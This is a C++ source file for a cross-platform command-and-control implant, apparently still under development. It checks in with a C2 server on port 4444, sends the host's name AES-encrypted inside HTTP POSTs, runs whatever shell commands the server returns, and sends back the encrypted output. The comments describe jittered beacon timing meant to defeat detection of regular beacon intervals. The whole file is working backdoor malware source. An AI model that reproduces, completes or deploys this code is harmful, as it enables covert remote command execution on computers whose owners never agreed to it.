//remember every thing is interconnected check protocol.h if you want to see the MsgType struct
//check net.h for the send_all , sned_frame _recv_all and _recv_frame functions
//every ifdef is to tell the compiler what to do for each OS since networking is different in windows than linux and mac
//anything you don't understand ask me or ask jeeve's(jeeve's was a web engine before google) fun fact
//we want platform independence 
//plus wait soon i am writing a custom linux driver
#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h>
    #include <windows.h>
#else
    #include <arpa/inet.h>
    #include <sys/socket.h>
    #include <unistd.h>
#endif

#include <cstdio>
#include <cstdlib>
#include <ctime> 
#include <cstring>
#include "net.h"
#include "http.h"


static const char*    C2_HOST      = "127.0.0.1";
static const uint16_t C2_PORT      = 4444;
static const int      BEACON_SLEEP = 5;

bool platform_init() {
#ifdef _WIN32
    WSADATA wsa;
    int err = WSAStartup(MAKEWORD(2,2), &wsa);
    if (err != 0) { printf("WSAStartup failed: %d\n", err); return false; }
#endif
    return true;
}

void platform_close_socket(socket_t sock) {
#ifdef _WIN32
    closesocket(sock);
#else
    close(sock);
#endif
}

void platform_sleep(int seconds) {
#ifdef _WIN32
    Sleep(seconds * 1000);
#else
    sleep(seconds);
#endif
}

socket_t connect_to_c2() {
    socket_t sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCK) { printf("[!] socket() failed!\n"); return INVALID_SOCK; }

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port   = htons(C2_PORT);

    if (inet_pton(AF_INET, C2_HOST, &server_addr.sin_addr) != 1) {
        printf("[!] inet_pton failed\n");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }

    if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) < 0) {
        printf("[!] connect() failed - server not up?\n");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }
    printf("[+] connected to %s:%d\n", C2_HOST, C2_PORT);
    return sock;
}

void get_hostname(char* buf, size_t buf_len) {
#ifdef _WIN32
    DWORD sz = (DWORD)buf_len;
    if (!GetComputerName(buf, &sz)) strncpy(buf, "unknown-win", buf_len);
#else
    if (gethostname(buf, buf_len)) strncpy(buf, "Unknown-linux", buf_len);
#endif
    buf[buf_len - 1] = '\0';
}

// ── jittered_sleep ────────────────────────────────────────────────────────────
// Sleeps for BEACON_SLEEP seconds ± JITTER_PCT percent.
// Makes beacon intervals irregular — defeats beacon regularity detection.
// Example: base=5, jitter=40 → sleeps between 3 and 7 seconds.

static const int JITTER_PCT = 80;  // jitter percentage — 40% of base interval

void jittered_sleep() {
    // rand() gives a pseudo-random int between 0 and RAND_MAX
    // We seed it once in main() with srand(time(nullptr))
    // Without seeding, rand() returns the same sequence every run

    // Calculate jitter range in milliseconds
    int base_ms    = BEACON_SLEEP * 1000;
    int jitter_ms  = (base_ms * JITTER_PCT) / 100;  // 40% of base

    // Random value between -jitter_ms and +jitter_ms
    // (rand() % (2 * jitter_ms)) gives 0 to 2*jitter_ms
    // subtracting jitter_ms centers it around 0
    int delta_ms   = (rand() % (2 * jitter_ms)) - jitter_ms;

    int sleep_ms   = base_ms + delta_ms;

    // Clamp to minimum 1 second — never sleep 0 or negative
    if (sleep_ms < 1000) sleep_ms = 1000;

    printf("[*] Sleeping %dms\n", sleep_ms);

#ifdef _WIN32
    Sleep(sleep_ms);
#else
    // POSIX sleep() takes seconds — use usleep() for milliseconds
    // usleep takes microseconds — multiply by 1000
    usleep(sleep_ms * 1000);
#endif
}




void beacon_loop() {
    char hostname[256];
    get_hostname(hostname, sizeof(hostname));
    printf("[*] Agent Hostname: %s\n", hostname);

    while (true) {
        socket_t sock = connect_to_c2();

        if (sock == INVALID_SOCK) {
            printf("[-] could not connect, retrying in %d\n", BEACON_SLEEP);
            jittered_sleep();
            continue;
        }

        // ── CHECKIN — encrypt hostname before sending ─────────────────────────
       // ── Build encrypted CHECKIN frame ─────────────────────────────────────
        // First build the raw TLV frame in a buffer, then wrap it in HTTP
        uint32_t hostname_len = (uint32_t)strlen(hostname);

        // Encrypt hostname
        uint8_t* enc_hostname = new uint8_t[hostname_len + 32];
        int enc_len = aes_encrypt((uint8_t*)hostname, (int)hostname_len, enc_hostname);
        if (enc_len < 0) {
            printf("[!] AES encrypt failed\n");
            delete[] enc_hostname;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        // Build TLV frame manually into a buffer
        // [ msg_type 1B ][ length 4B ][ encrypted payload ]
        uint32_t frame_len = 5 + (uint32_t)enc_len;
        uint8_t* frame_buf = new uint8_t[frame_len];
        frame_buf[0] = (uint8_t)MsgType::CHECKIN;
        uint32_t net_len = htonl((uint32_t)enc_len);
        memcpy(frame_buf + 1, &net_len, 4);
        memcpy(frame_buf + 5, enc_hostname, enc_len);
        delete[] enc_hostname;

        // Send the TLV frame wrapped in an HTTP POST
        if (!http_send_request(sock, frame_buf, frame_len)) {
            printf("[!] HTTP send failed\n");
            delete[] frame_buf;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }
        delete[] frame_buf;
        printf("[+] CHECKIN sent over HTTP\n");

        // ── Read HTTP response — contains TLV frame ───────────────────────────
        uint8_t* http_body = nullptr;
        uint32_t http_body_len = 0;

        if (!http_recv_response(sock, http_body, http_body_len)) {
            printf("[!] HTTP response failed\n");
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        // Parse TLV frame out of HTTP body
        if (http_body_len < 5) {
            printf("[!] HTTP body too short\n");
            delete[] http_body;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        MsgType  resp_type = (MsgType)http_body[0];
        uint32_t payload_len;
        memcpy(&payload_len, http_body + 1, 4);
        payload_len = ntohl(payload_len);

        uint8_t* resp_buf = nullptr;
        uint32_t resp_len = 0;

        if (payload_len > 0 && payload_len <= http_body_len - 5) {
            // Decrypt the payload
            uint8_t* plain = new uint8_t[payload_len];
            int plain_len = aes_decrypt(http_body + 5, (int)payload_len, plain);
            if (plain_len < 0) {
                printf("[!] AES decrypt failed\n");
                delete[] plain;
                delete[] http_body;
                platform_close_socket(sock);
                jittered_sleep();
                continue;
            }
            resp_buf = plain;
            resp_len = (uint32_t)plain_len;
        }
        delete[] http_body;
        // ── Dispatch ──────────────────────────────────────────────────────────
        switch (resp_type) {

        case MsgType::NOOP:
            printf("[*] NOOP received, going back to bed %ds\n", BEACON_SLEEP);
            
            break;

        case MsgType::TASK: {
            char cmd[512] = {0};
            uint32_t copy_len = resp_len < sizeof(cmd) - 1 ? resp_len : sizeof(cmd) - 1;
            memcpy(cmd, resp_buf, copy_len);
            cmd[copy_len] = '\0';
            printf("[*] Executing: %s\n", cmd);

            char output[4096] = {0};
            size_t total = 0;

#ifdef _WIN32
            FILE* pipe = _popen(cmd, "r");
#else
            FILE* pipe = popen(cmd, "r");
#endif
            if (!pipe) {
                strncpy(output, "popen() failed", sizeof(output) - 1);
                total = strlen(output);
            } else {
                size_t chunk;
                while ((chunk = fread(output + total, 1,
                                      sizeof(output) - total - 1, pipe)) > 0) {
                    total += chunk;
                    if (total >= sizeof(output) - 1) break;
                }
#ifdef _WIN32
                _pclose(pipe);
#else
                pclose(pipe);
#endif
            }

            printf("[*] Sending result (%zu bytes)\n", total);

            // Close the current connection — RESULT goes on a new one
            delete[] resp_buf;
            resp_buf = nullptr;
            platform_close_socket(sock);

            // Open a new connection just for the RESULT
            sock = connect_to_c2();
            if (sock == INVALID_SOCK) {
                printf("[!] Failed to reconnect for RESULT\n");
                jittered_sleep();
                continue;
            }

            // Encrypt the output
            uint8_t* enc_result = new uint8_t[total + 32];
            int enc_result_len = aes_encrypt((uint8_t*)output, (int)total,
                                              enc_result);
            if (enc_result_len < 0) {
                printf("[!] AES encrypt failed on RESULT\n");
                delete[] enc_result;
                platform_close_socket(sock);
                jittered_sleep();
                continue;
            }

            // Build TLV frame
            uint32_t res_frame_len = 5 + (uint32_t)enc_result_len;
            uint8_t* res_frame     = new uint8_t[res_frame_len];
            res_frame[0] = (uint8_t)MsgType::RESULT;
            uint32_t res_net_len = htonl((uint32_t)enc_result_len);
            memcpy(res_frame + 1, &res_net_len, 4);
            memcpy(res_frame + 5, enc_result, enc_result_len);
            delete[] enc_result;

            // Send as HTTP POST
            if (!http_send_request(sock, res_frame, res_frame_len)) {
                printf("[!] Failed to send RESULT\n");
            } else {
                printf("[+] RESULT sent\n");
            }
            delete[] res_frame;

            // Read the server's ACK response
            uint8_t* ack_buf = nullptr;
            uint32_t ack_len = 0;
            http_recv_response(sock, ack_buf, ack_len);
            delete[] ack_buf;

            // Fall through to close and sleep
            platform_close_socket(sock);
            jittered_sleep();
            continue;  // skip the normal close/sleep at bottom of loop
        }

        default:
            printf("[!] Unknown message type: 0x%02x\n", (uint8_t)resp_type);
            break;
        }

        // Normal cleanup for NOOP and default cases
        // TASK case uses continue so it never reaches here
        delete[] resp_buf;
        platform_close_socket(sock);
        jittered_sleep();
    }
}

int main() {
    if (!platform_init()) return 1;
    srand((unsigned int)time(nullptr));  // seed the RNG with current time
                                         // without this rand() is deterministic
    printf("[*] C2 AGENT STARTING\n");
    printf("[*] rand test: %d %d %d\n", rand()%10, rand()%10, rand()%10);
    beacon_loop();
    return 0;
}
